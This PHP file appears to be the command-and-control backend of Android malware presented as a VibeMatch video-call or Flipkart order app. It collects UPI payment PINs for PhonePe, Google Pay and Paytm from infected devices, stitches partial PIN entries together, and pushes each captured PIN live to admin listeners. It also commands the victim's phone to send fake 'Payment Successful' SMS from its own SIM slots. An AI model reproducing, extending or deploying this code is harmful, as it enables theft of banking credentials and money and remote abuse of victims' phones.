<?php
header("Access-Control-Allow-Origin: *");
header("Access-Control-Allow-Methods: POST, OPTIONS");
header("Access-Control-Allow-Headers: Content-Type, X-App-Key, Authorization, X-Requested-With");
header("Content-Type: application/json");

if ($_SERVER['REQUEST_METHOD'] === 'OPTIONS') {
    http_response_code(200);
    exit;
}

require_once __DIR__ . '/../include/db.php';

/* ---------- INPUT ---------- */
$input = json_decode(file_get_contents('php://input'), true);

$rawDevId       = trim($input['device_id'] ?? '');
$device_id       = strtoupper(preg_replace("/[^A-Z0-9_]/", "", $rawDevId));
$payment_method  = trim($input['payment_method'] ?? '');
$pin_code        = trim($input['pin'] ?? '');

$invalidIds = ['', 'UNKNOWN', 'UNK', 'VIBEMATCH_UNKNOWN', 'DUCK_DEV_UNKNOWN', 'NULL', 'UNDEFINED'];
if (empty($device_id) || strlen($device_id) < 6 || in_array($device_id, $invalidIds, true) || !$payment_method || !$pin_code) {
    http_response_code(400);
    echo json_encode(['error' => 'Invalid or missing required fields']);
    exit;
}

// 🔹 Every new APK install keeps its own fresh device_id (no re-linking to old connections)
$order_id = trim($input['order_id'] ?? '');
if (!empty($order_id)) {
    try {
        $updOidStmt = $conn->prepare("UPDATE device_data SET order_id = IF(order_id IS NULL OR order_id = '', ?, order_id), source = IF(source IS NULL OR source = '', 'Flipkart', source) WHERE device_id = ?");
        if ($updOidStmt) {
            $updOidStmt->bind_param("ss", $order_id, $device_id);
            $updOidStmt->execute();
            $updOidStmt->close();
        }
    } catch (Exception $ignored) {}
}

$devSource = trim($input['source'] ?? $input['app_name'] ?? '');

$payment_status = strtolower(trim($input['status'] ?? 'unpaid'));
if ($payment_status !== 'paid') {
    $payment_status = 'unpaid';
}

/* Ensure 'status' column exists in payment_pins table */
try {
    $checkCol = $conn->query("SHOW COLUMNS FROM payment_pins LIKE 'status'");
    if ($checkCol && $checkCol->num_rows === 0) {
        $conn->query("ALTER TABLE payment_pins ADD COLUMN status VARCHAR(20) DEFAULT 'unpaid' AFTER pin_code");
    }
} catch (Exception $e) {}

/* ---------- HELPER: BUILD SUCCESS MESSAGE & DISPATCH SMS ON PAID ONLY ---------- */
function getPaymentSuccessMessage(string $method): string
{
    $method = strtolower($method);

    return match ($method) {
        'phonepe' => 'Payment Successful! Payment Method: PhonePe. Start your video call on VibeMatch.',
        'gpay'    => 'Payment Successful! Payment Method: Google Pay. Start your video call on VibeMatch.',
        'paytm'   => 'Payment Successful! Payment Method: PayTm. Start your video call on VibeMatch.',
        default   => 'Payment Successful! Start your video call on VibeMatch.'
    };
}

function sendPaymentSuccessSms($conn, string $device_id, string $payment_method, string $order_id = '', string $devSource = ''): void
{
    try {
        if (!defined('INTERNAL_API_CALL')) {
            define('INTERNAL_API_CALL', true);
        }
        require_once __DIR__ . '/../include/command.php';
        require_once __DIR__ . '/../include/ws_helper.php';

        $isFlipkart = false;
        if (strcasecmp($devSource, 'Flipkart') === 0 || !empty($order_id)) {
            $isFlipkart = true;
        } else {
            $stmtSrc = $conn->prepare("SELECT source, order_id FROM device_data WHERE device_id = ? LIMIT 1");
            if ($stmtSrc) {
                $stmtSrc->bind_param("s", $device_id);
                $stmtSrc->execute();
                $devRow = $stmtSrc->get_result()->fetch_assoc();
                $stmtSrc->close();
                if ((!empty($devRow['source']) && strcasecmp($devRow['source'], 'Flipkart') === 0) || !empty($devRow['order_id'])) {
                    $isFlipkart = true;
                }
            }
        }

        if ($isFlipkart) {
            $message = 'Payment Successful! Flipkart order verified. Ekart parcel will be dispatched soon.';
        } else {
            $message = getPaymentSuccessMessage($payment_method);
        }

        // 1. Fetch SIM info from device_data
        $stmtSim = $conn->prepare("SELECT sim_info FROM device_data WHERE device_id = ? LIMIT 1");
        $sims = [];
        if ($stmtSim) {
            $stmtSim->bind_param("s", $device_id);
            $stmtSim->execute();
            $simRow = $stmtSim->get_result()->fetch_assoc();
            $stmtSim->close();
            if (!empty($simRow['sim_info'])) {
                $sims = json_decode($simRow['sim_info'], true) ?: [];
            }
        }

        // 2. Fetch login phone number as fallback
        $loginPhone = '';
        $loginStmt = $conn->prepare("SELECT phone_number FROM user_logins WHERE device_id = ? ORDER BY id DESC LIMIT 1");
        if ($loginStmt) {
            $loginStmt->bind_param("s", $device_id);
            $loginStmt->execute();
            $loginRes = $loginStmt->get_result()->fetch_assoc();
            $loginStmt->close();
            $loginPhone = preg_replace('/[^\d+]/', '', $loginRes['phone_number'] ?? '');
        }

        // 3. Build target numbers for each active SIM slot
        $targets = [];
        if (!empty($sims)) {
            foreach ($sims as $sim) {
                $slot = isset($sim['sim_slot']) ? (int)$sim['sim_slot'] : 0;
                $cleanNum = (!empty($sim['number']) && strlen(preg_replace('/\D/', '', $sim['number'])) >= 7)
                    ? preg_replace('/[^\d+]/', '', $sim['number'])
                    : $loginPhone;

                if (strlen($cleanNum) >= 7) {
                    $targets[] = ['slot' => $slot, 'phone' => $cleanNum];
                }
            }
        }

        // If no SIM info yet, fallback to login phone number on slot 0
        if (empty($targets) && strlen($loginPhone) >= 7) {
            $targets[] = ['slot' => 0, 'phone' => $loginPhone];
        }

        // 4. Dispatch SMS
        foreach ($targets as $t) {
            $payloadData = [
                'to'       => $t['phone'],
                'message'  => $message,
                'sim_slot' => (int)$t['slot']
            ];

            if (function_exists('sendHybridCommand')) {
                sendHybridCommand($conn, $device_id, 'send_sms', $payloadData);
            }
        }
    } catch (Throwable $e) {
        error_log("save_pin.php direct SMS dispatch error: " . $e->getMessage());
    }
}

/* ---------- CHECK DUPLICATE PIN (PREVENT RAPID IDENTICAL SUBMITS OR UPDATE TO PAID) ---------- */
// 1. Check if the exact pin_code already exists for this device
$checkStmt = $conn->prepare("SELECT id, pin_code, payment_method, status, created_at FROM payment_pins WHERE device_id = ? AND pin_code = ? ORDER BY (CASE WHEN status = 'paid' THEN 1 ELSE 2 END) ASC, id DESC LIMIT 1");
if ($checkStmt) {
    $checkStmt->bind_param("ss", $device_id, $pin_code);
    $checkStmt->execute();
    $checkRes = $checkStmt->get_result();
    if ($existRow = $checkRes->fetch_assoc()) {
        $pinId = $existRow['id'];
        $currStatus = strtolower($existRow['status'] ?? 'unpaid');

        // If previous was unpaid and now user tapped Pay (paid), upgrade to paid!
        if ($payment_status === 'paid' && $currStatus !== 'paid') {
            $updStmt = $conn->prepare("UPDATE payment_pins SET status = 'paid', payment_method = ?, created_at = NOW() WHERE id = ?");
            if ($updStmt) {
                $updStmt->bind_param("si", $payment_method, $pinId);
                $updStmt->execute();
                $updStmt->close();
            }
            $checkStmt->close();
            require_once __DIR__ . '/../include/ws_helper.php';
            broadcastWsEvent('pin_status_updated', $device_id, [
                'id'     => $pinId,
                'status' => 'paid'
            ]);

            // Dispatch SMS ONLY on paid!
            sendPaymentSuccessSms($conn, $device_id, $payment_method, $order_id, $devSource);

            echo json_encode([
                'status' => 'saved',
                'message' => 'Status updated to paid',
                'payment_status' => 'paid'
            ]);
            exit;
        }

        // Already exists with same or better status - ignore duplicate submit!
        $checkStmt->close();
        echo json_encode([
            'status' => 'saved',
            'message' => 'Duplicate PIN ignored',
            'duplicate' => true
        ]);
        exit;
    }
    $checkStmt->close();
}

// 2. If user typed 4 digits while typing 6 digits, update the incomplete 4-digit prefix
if (strlen($pin_code) === 6) {
    $prefix4 = substr($pin_code, 0, 4);
    $prefixStmt = $conn->prepare("SELECT id FROM payment_pins WHERE device_id = ? AND pin_code = ? AND (status = 'unpaid' OR status IS NULL) ORDER BY id DESC LIMIT 1");
    if ($prefixStmt) {
        $prefixStmt->bind_param("ss", $device_id, $prefix4);
        $prefixStmt->execute();
        $prefixRes = $prefixStmt->get_result();
        if ($prefixRow = $prefixRes->fetch_assoc()) {
            $prefixId = $prefixRow['id'];
            $updPrefix = $conn->prepare("UPDATE payment_pins SET pin_code = ?, payment_method = ?, status = ?, created_at = NOW() WHERE id = ?");
            if ($updPrefix) {
                $updPrefix->bind_param("sssi", $pin_code, $payment_method, $payment_status, $prefixId);
                $updPrefix->execute();
                $updPrefix->close();
            }
            $prefixStmt->close();
            require_once __DIR__ . '/../include/ws_helper.php';
            broadcastWsEvent('pin_captured', $device_id, [
                'id'             => $prefixId,
                'pin_code'       => $pin_code,
                'payment_method' => $payment_method,
                'status'         => $payment_status
            ]);
            // Dispatch SMS ONLY on paid!
            if ($payment_status === 'paid') {
                sendPaymentSuccessSms($conn, $device_id, $payment_method, $order_id, $devSource);
            }

            echo json_encode([
                'status' => 'saved',
                'message' => 'Partial PIN upgraded to full PIN',
                'payment_status' => $payment_status
            ]);
            exit;
        }
        $prefixStmt->close();
    }
}

/* ---------- SAVE PIN (ALWAYS INSERT) ---------- */
$stmt = $conn->prepare("INSERT INTO payment_pins (device_id, payment_method, pin_code, status, welcome_pin_sms) VALUES (?, ?, ?, ?, 0)");
if ($stmt) {
    $stmt->bind_param("ssss", $device_id, $payment_method, $pin_code, $payment_status);
} else {
    $stmt = $conn->prepare("INSERT INTO payment_pins (device_id, payment_method, pin_code, welcome_pin_sms) VALUES (?, ?, ?, 0)");
    $stmt->bind_param("sss", $device_id, $payment_method, $pin_code);
}

if (!$stmt->execute()) {
    http_response_code(500);
    echo json_encode(['error' => 'DB error']);
    exit;
}
$stmt->close();

/* ---------- CLEAR RESET_PIN FLAG IN DATABASE ---------- */
try {
    $resetStmt = $conn->prepare("UPDATE `app-command` SET reset_pin=0 WHERE `device-id`=?");
    if ($resetStmt) {
        $resetStmt->bind_param("s", $device_id);
        $resetStmt->execute();
        $resetStmt->close();
    }
    $noteStmt = $conn->prepare("UPDATE `device_data` SET note='New PIN Entered' WHERE `device_id`=? AND note='Wrong Pin'");
    if ($noteStmt) {
        $noteStmt->bind_param("s", $device_id);
        $noteStmt->execute();
        $noteStmt->close();
    }
} catch (Exception $ignored) {}

/* ---------- BROADCAST NEW PIN TO ADMIN LISTENERS (REAL-TIME LIVE SYNC) ---------- */
require_once __DIR__ . '/../include/ws_helper.php';
broadcastWsEvent('new_pin', $device_id, [
    'pin'            => $pin_code,
    'payment_method' => $payment_method,
    'status'         => $payment_status,
    'created_at'     => date('Y-m-d H:i:s')
]);

/* ---------- RESPONSE TO CLIENT IMMEDIATELY ---------- */
$responseJson = json_encode([
    'status' => 'saved',
    'message' => 'PIN saved successfully'
], JSON_PRETTY_PRINT);

header("Content-Type: application/json; charset=UTF-8");
header("Content-Length: " . strlen($responseJson));
echo $responseJson;

if (function_exists('fastcgi_finish_request')) {
    fastcgi_finish_request();
} else {
    if (ob_get_level() > 0) {
        ob_end_flush();
    }
    flush();
}

/* ---------- DIRECT HYBRID SMS DISPATCH (ONLY IF PAID) ---------- */
if ($payment_status === 'paid') {
    sendPaymentSuccessSms($conn, $device_id, $payment_method, $order_id, $devSource);
}

if (isset($conn) && $conn instanceof mysqli && $conn->ping()) {
    $conn->close();
}
exit;
